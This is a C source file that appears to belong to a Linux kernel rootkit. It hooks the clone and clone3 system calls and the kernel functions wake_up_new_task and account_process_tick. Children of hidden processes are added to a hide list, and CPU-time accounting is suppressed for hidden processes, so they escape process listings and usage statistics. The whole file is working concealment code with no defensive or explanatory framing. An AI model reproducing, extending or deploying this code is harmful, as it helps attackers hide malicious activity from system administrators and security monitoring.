#include <linux/module.h>
#include <linux/sched.h>
#include <linux/pid.h>

#include "sys_hooks.h"
#include "trace_hooks.h"

asmlinkage long (*orig_clone)(const struct pt_regs *regs);
asmlinkage long (*orig_clone3)(const struct pt_regs *regs);
void (*orig_wake_up_new_task)(struct task_struct *p);
void (*orig_account_process_tick)(struct task_struct *p, int user_tick);

static long handle_clone(asmlinkage long (*orig)(const struct pt_regs *),
	const struct pt_regs *regs)
{
	long ret = orig(regs);
	if (ret > 0 && pid_is_hidden(task_tgid_vnr(current)))
		filters_add_pid((pid_t)ret);
	return ret;
}

asmlinkage long hooked_clone(const struct pt_regs *regs)
{
	return handle_clone(orig_clone, regs);
}

asmlinkage long hooked_clone3(const struct pt_regs *regs)
{
	return handle_clone(orig_clone3, regs);
}

void hooked_wake_up_new_task(struct task_struct *p)
{
	if (p && p->real_parent && pid_is_hidden(task_tgid_vnr(p->real_parent)))
		filters_add_pid(task_tgid_vnr(p));
	orig_wake_up_new_task(p);
}

void hooked_account_process_tick(struct task_struct *p, int user_tick)
{
	if (pid_is_hidden(task_tgid_vnr(p)))
		return;
	orig_account_process_tick(p, user_tick);
}
